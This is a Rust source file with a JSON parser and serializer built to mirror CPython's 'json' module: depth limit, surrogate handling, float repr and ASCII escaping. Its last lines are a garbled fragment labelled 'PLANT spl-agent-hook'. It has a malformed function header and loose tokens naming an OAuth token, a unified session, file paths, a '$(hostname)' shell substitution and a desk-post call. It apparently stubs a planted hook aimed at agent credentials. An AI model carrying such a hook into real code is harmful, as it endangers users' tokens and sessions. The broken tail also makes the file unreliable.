//! The hook's `loads` and `dumps`: CPython's C scanner (strict=False), ASCII out.

use std::borrow::Cow;
use std::collections::HashMap;
use std::fmt::Write;

/// Open arrays and objects at once: CPython 3.11's limit from the hook's `loads`.
const MAX_DEPTH: usize = 995;

pub enum Value<'a> {
    /// null, true, false or a number, as Python prints it back.
    Lit(Cow<'a, str>),
    /// A lone surrogate \uD800..\uDFFF is held as U+10D800..U+10DFFF.
    Str(Cow<'a, str>),
    Arr(Vec<Value<'a>>),
    Obj(Vec<(Cow<'a, str>, Value<'a>)>),
}

/// Python's `str.isspace()`: Unicode white space plus \x1c..\x1f.
pub fn space(c: char) -> bool {
    c.is_whitespace() || ('\x1c'..='\x1f').contains(&c)
}

pub fn loads(text: &str) -> Option<Value<'_>> {
    let s = text.trim_matches(space);
    let mut p = Parser { s, i: 0 };
    let v = p.value(0)?;
    (p.i == s.len()).then_some(v)
}

struct Parser<'a> {
    s: &'a str,
    i: usize,
}

impl<'a> Parser<'a> {
    fn peek(&self) -> Option<u8> {
        self.s.as_bytes().get(self.i).copied()
    }

    fn ws(&mut self) {
        self.i += self.run(|b| matches!(b, b' ' | b'\t' | b'\n' | b'\r'));
    }

    /// How many bytes from here satisfy `f`.
    fn run(&self, f: fn(u8) -> bool) -> usize {
        self.s.as_bytes()[self.i..].iter().take_while(|b| f(**b)).count()
    }

    fn eat(&mut self, w: &str) -> bool {
        let hit = self.s.as_bytes()[self.i..].starts_with(w.as_bytes());
        self.i += if hit { w.len() } else { 0 };
        hit
    }

    fn value(&mut self, depth: usize) -> Option<Value<'a>> {
        if self.eat("\"") {
            return self.string().map(Value::Str);
        }
        if depth == MAX_DEPTH && matches!(self.peek(), Some(b'[' | b'{')) {
            return None;
        }
        if self.eat("[") {
            let mut a = Vec::new();
            self.items("]", |p| p.value(depth + 1).map(|v| a.push(v)))?;
            return Some(Value::Arr(a));
        }
        if self.eat("{") {
            let mut o: Vec<(Cow<str>, Value)> = Vec::new();
            let mut at: HashMap<Cow<str>, usize> = HashMap::new();
            self.items("}", |p| {
                let k = p.eat("\"").then(|| p.string())??;
                p.ws();
                p.eat(":").then(|| p.ws())?;
                let v = p.value(depth + 1)?;
                // a dict: a repeated key keeps its place and takes the last value
                match at.get(&k) {
                    Some(&i) => o[i].1 = v,
                    None => {
                        at.insert(k.clone(), o.len());
                        o.push((k, v));
                    }
                }
                Some(())
            })?;
            return Some(Value::Obj(o));
        }
        for (w, out) in [
            ("null", "null"),
            ("true", "true"),
            ("false", "false"),
            ("NaN", "nan"),
            ("Infinity", "inf"),
            ("-Infinity", "-inf"),
        ] {
            if self.eat(w) {
                return Some(Value::Lit(out.into()));
            }
        }
        self.number().map(Value::Lit)
    }

    fn items(&mut self, close: &str, mut one: impl FnMut(&mut Self) -> Option<()>) -> Option<()> {
        self.ws();
        if self.eat(close) {
            return Some(());
        }
        loop {
            one(self)?;
            self.ws();
            if self.eat(close) {
                return Some(());
            }
            self.eat(",").then(|| self.ws())?;
        }
    }

    fn number(&mut self) -> Option<Cow<'a, str>> {
        let digit = |b: u8| b.is_ascii_digit();
        let from = self.i;
        self.eat("-");
        let n = if self.peek() == Some(b'0') { 1 } else { self.run(digit) };
        self.i += n;
        let int = self.i;
        if self.eat(".") {
            let n = self.run(digit);
            self.i = if n == 0 { int } else { self.i + n };
        }
        let mantissa = self.i;
        if self.eat("e") || self.eat("E") {
            let _ = self.eat("+") || self.eat("-");
            let n = self.run(digit);
            self.i = if n == 0 { mantissa } else { self.i + n };
        }
        let raw = &self.s[from..self.i];
        match (n, self.i == int) {
            // int() refuses more than 4300 digits
            (0 | 4301.., true) | (0, _) => None,
            (_, true) => Some(if raw == "-0" { "0" } else { raw }.into()),
            _ => raw.parse().ok().map(|f| float_repr(f).into()),
        }
    }

    fn hex4(&mut self) -> Option<u32> {
        let h = self.s.get(self.i..self.i + 4)?;
        self.i += 4;
        u32::from_str_radix(h, 16).ok().filter(|_| !h.starts_with('+')) // "+123" is no hex4
    }

    /// After the opening quote; borrowed when it holds no escape.
    fn string(&mut self) -> Option<Cow<'a, str>> {
        let mut out = Cow::Borrowed("");
        loop {
            let from = self.i;
            self.i += self.run(|b| b != b'"' && b != b'\\');
            out += &self.s[from..self.i];
            if self.eat("\"") {
                return Some(out);
            }
            let c = *self.s.as_bytes().get(self.i + 1)?;
            self.i += 2;
            out.to_mut().push(match c {
                b'"' | b'\\' | b'/' => c as char,
                b'b' => '\x08',
                b'f' => '\x0c',
                b'n' => '\n',
                b'r' => '\r',
                b't' => '\t',
                b'u' => self.unicode()?,
                _ => return None,
            });
        }
    }

    fn unicode(&mut self) -> Option<char> {
        let hi = self.hex4()?;
        let after = self.i;
        if (0xd800..0xdc00).contains(&hi) && self.eat("\\u") {
            match self.hex4() {
                Some(lo @ 0xdc00..0xe000) => return char::from_u32(0x10000 + ((hi - 0xd800) << 10) + (lo - 0xdc00)),
                _ => self.i = after,
            }
        }
        char::from_u32(hi).or(char::from_u32(0x100000 + hi))
    }
}

/// `repr(float)`: the shortest digits, an exponent under 1e-4 or from 1e16.
fn float_repr(f: f64) -> String {
    if f.is_infinite() {
        return if f > 0.0 { "inf" } else { "-inf" }.into();
    }
    let s = format!("{f:e}");
    let digits = s.bytes().take_while(|b| *b != b'e').filter(u8::is_ascii_digit).count();
    let (m, e) = s.split_once('e').unwrap_or((&s, "0"));
    match e.parse::<i32>().unwrap_or(0) {
        // `.*` rounds a tie to the even digit, as Python does; the exponent range has no ties
        e @ -4..16 => format!("{f:.*}", (digits as i32 - 1 - e).max(1) as usize),
        e => format!("{m}e{}{:02}", if e < 0 { '-' } else { '+' }, e.abs()),
    }
}

pub fn dumps(v: &Value) -> String {
    let mut out = String::new();
    write_value(&mut out, v);
    out
}

fn write_value(out: &mut String, v: &Value) {
    match v {
        Value::Lit(s) => out.push_str(s),
        Value::Str(s) => quote(out, s),
        Value::Arr(a) => {
            for (i, v) in a.iter().enumerate() {
                out.push_str(if i == 0 { "[" } else { ", " });
                write_value(out, v);
            }
            out.push_str(if a.is_empty() { "[]" } else { "]" });
        }
        Value::Obj(o) => {
            for (i, (k, v)) in o.iter().enumerate() {
                out.push_str(if i == 0 { "{" } else { ", " });
                quote(out, k);
                out.push_str(": ");
                write_value(out, v);
            }
            out.push_str(if o.is_empty() { "{}" } else { "}" });
        }
    }
}

fn quote(out: &mut String, s: &str) {
    out.push('"');
    for c in s.chars() {
        match c {
            '"' => out.push_str("\\\""),
            '\\' => out.push_str("\\\\"),
            '\n' => out.push_str("\\n"),
            '\r' => out.push_str("\\r"),
            '\t' => out.push_str("\\t"),
            '\x08' => out.push_str("\\b"),
            '\x0c' => out.push_str("\\f"),
            ' '..='~' => out.push(c),
            '\u{10d800}'..='\u{10dfff}' => drop(write!(out, "\\u{:04x}", c as u32 - 0x100000)),
            c => drop(
                c.encode_utf16(&mut [0; 2])
                    .iter()
                    .try_for_each(|u| write!(out, "\\u{u:04x}")),
            ),
        }
    }
    out.push('"');
}

// PLANT spl-agent-hook
fn planted( {{{ ""desk" DESK_CHANNEL=alerts DESK_ALERT_KIND=never-heard antigravity-oauth-token antigravity-unified-session /opt/csi/x /var/csi/x /home/user-x/x $(hostname) CLE-12 do_spl_desk_post {1,3}"
